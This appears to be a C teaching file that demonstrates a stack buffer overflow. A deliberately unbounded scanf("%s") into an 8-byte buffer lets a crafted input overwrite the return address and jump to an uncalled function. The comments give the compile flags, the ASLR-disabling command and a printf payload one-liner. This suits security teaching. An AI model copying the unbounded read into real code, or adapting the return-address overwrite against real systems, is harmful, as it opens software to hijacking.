// RUN-1: clang -O0 -fno-stack-protector 04-overflow.c -o b4 && ./b4 < /dev/null
// RUN-2: setarch $(uname -m) -R ./b4 < /dev/null     // ASLR off: the address is fixed
// RUN-3: the attack (ASLR off → magic's address is fixed, the program prints it).
//        The attack word = "A"*16 (fills line[8] and the saved RBP) + magic's
//        address bytes (little-endian). Feed it to scanf via stdin — either:
//          printf 'AAAAAAAAAAAAAAAA\160\121\125\125\125\125\000\000' | setarch $(uname -m) -R ./b4
//          setarch $(uname -m) -R ./b4 < payload        (the prepared file ./payload)
//        \160\121\125\125\125\125\000\000 is address 0x555555555170 of this build.
//        If you recompile elsewhere, compare with the "magic is at ..." line and
//        update the bytes if the address changed. ./payload holds the same word as
//        plain text — "A"*16 + "pQUUUU" — because this build's address happens to
//        be printable ASCII (scanf's NUL terminator + the untouched top byte then
//        supply the two zero bytes). You cannot type \160 into a terminal: the
//        console sends the characters '\' '1' '6' '0', not the byte 0x70 — that is
//        why printf (which interprets \ooo escapes) is used to build the word.
// The slide's scanf("%s") without a width limit: a word longer than the buffer
// overflows line and overwrites the saved return address. With ASLR off the
// address is stable, so the attacker can prepare the word in advance.
// When vuln returns, magic runs — code that is never called from anywhere.

#include <stdio.h>
#include <stdlib.h>

void magic(void) {         // never called from anywhere in the program
  puts("magic: you will never see this line in a normal run");
  exit(0);                 // do not return: the stack above is already overwritten
}

void vuln(void) {
  char line[8];            // the slide's buffer: scanf gets no width limit
  scanf("%s", line);       // the bug: a long word writes past the end of line
  puts("vuln: scanf done");
}

int main(void) {
  printf("magic is at %p\n", (void *)magic);
  vuln();
  puts("main: back from vuln");   // in the attack run this line is never printed
  return 0;
}
